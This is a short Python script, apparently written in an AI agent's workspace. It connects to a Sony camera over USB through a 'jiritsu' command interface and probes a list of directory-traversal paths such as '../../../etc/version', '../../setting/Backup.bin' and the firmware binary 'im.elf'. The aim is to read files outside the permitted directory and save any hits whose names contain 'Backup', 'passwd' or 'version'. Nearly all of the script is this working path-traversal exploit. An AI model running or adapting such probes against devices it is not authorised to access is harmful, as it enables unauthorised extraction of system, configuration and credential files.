import os, sys
WS = r'C:\Users\bilib\Documents\deepseek-harness\default-workspace\camtool-win'
os.environ.setdefault('PMCA_ROOT', os.path.join(WS, 'Sony-PMCA-RE-master'))
os.environ.setdefault('CAM_USB_TIMEOUT', '30000')
sys.path.insert(0, WS)
import jiritsu_lib as jl

j = jl.connect(timeout=60, verbose=True)
if not j:
    print('connect failed', jl.LAST_ERROR); sys.exit(1)

def try_read(path, note=''):
    try:
        st, _ = j.jiritsu(15, b'\0' + path.encode() + b'\0')
        if st != 0:
            print('%-52s select st=%r' % (path, st)); return
        st2, data = j.jiritsu(17, b'\0\xff\0')
        print('%-52s select=0 read st=%r len=%s %s' % (path, st2, len(data), data[:16].hex()))
        if st2 == 0 and len(data) > 0 and ('Backup' in path or 'passwd' in path or 'version' in path):
            name = os.path.basename(path.replace('..', '_')) or 'dump'
            out = os.path.join(r'C:\Users\bilib\Documents\deepseek-harness\default-workspace', 'cam_' + name)
            open(out, 'wb').write(data)
            print('   saved ->', out, len(data))
    except Exception as e:
        print('%-52s !! %s: %s' % (path, type(e).__name__, e))

base = '/tmp/jiritsu/'
cands = [
    base + '../probe.txt',
    base + '../../probe.txt',
    base + '../../../probe.txt',
    base + '../../setting/Backup.bin',
    base + '../../../setting/Backup.bin',
    base + '../../../etc/version',
    base + '../../../proc/version',
    base + '../../../usr/bin/im.elf',
    base + '../../../../setting/Backup.bin',
    '/tmp/jiritsu/./../jiritsu/probe.txt',
]
for c in cands:
    try_read(c)
try:
    j.stop()
except Exception:
    pass
